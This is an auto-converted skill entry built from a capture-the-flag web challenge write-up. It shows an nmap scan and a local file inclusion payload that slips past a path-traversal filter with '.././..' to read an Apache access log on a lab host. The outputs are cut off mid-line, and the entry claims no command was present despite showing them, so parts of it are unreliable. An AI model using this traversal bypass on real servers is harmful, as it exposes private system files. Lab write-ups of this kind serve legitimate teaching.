---
id: challenge-test-page-not-to-be-deployed-dcd598
name: Test Page. Not to be Deployed
description: Public write-up for Test Page. Not to be Deployed.
category: web
triggers: [test page. not to be deployed, lfi, unknown, test, page., not, deployed]
tools: [nmap, feroxbuster, dirb, burpsuite, curl, wget, netcat, python, strings, file, git]
artifacts: [.log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-8fc8ce4993c2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Test Page. Not to be Deployed

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-8fc8ce4993c2.json` (`TECH-2134FCE6323785BB`)
**Source validation:** `imported`

## When to use

- Test Page. Not to be Deployed
- lfi
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(kali㉿kali)-[~] └─$ sudo nmap -sC -sV -T4 -A {target_ip} Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-25 11:48 EDT Nmap scan report for {target_ip} Host is up (0.23s latency). Not shown: 998 closed tcp ports (reset) PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 9f:1d:2c:9d:6c:a4:0e:46:40:50:6f:ed:cf:1c:f3:8c (RSA) | 256 63:73:27:c7:61:04:25:6a:08:70:7a:36:b2:f2:84:0d (ECDSA) |_ 256 b6:4e:d2:9c:37:85:d6:76:53

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: The code is checking that the 2 below conditions are met about the injected content: it should not contain ../.. it should contain /var/www/html/development_testing We can bypass the path traversal protection by replacing ../.. with .././.., as follows: http://mafialive.thm/test.php?view=/var/www/html/development_testing/.././.././../log/apache2/access.log {target_ip} - - [25/Sep/2022:21:18:45 +0530] "GET / HTTP/1.0" 200 19462 "-" "-" {target_ip} - - [25/Sep/2022:21:19:03 +0530] "GET / HTTP/1.1" 200 3888 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0" {target_ip} - - [25/Sep/2022:21:19:03 +0530] "GET / HTTP/1.0" 200 19462 "-" "-" {target_ip} - - [25/Sep/2022:21:19:03 +0530] "GET /nmaplowercheck1664120943 HTTP/1.1" 404 455 "-" "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)" {target_ip} - - [25/Sep/2022:21:19:03 +0530] "PROPFIND / HTTP/1.1" 405 523 "-" 

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
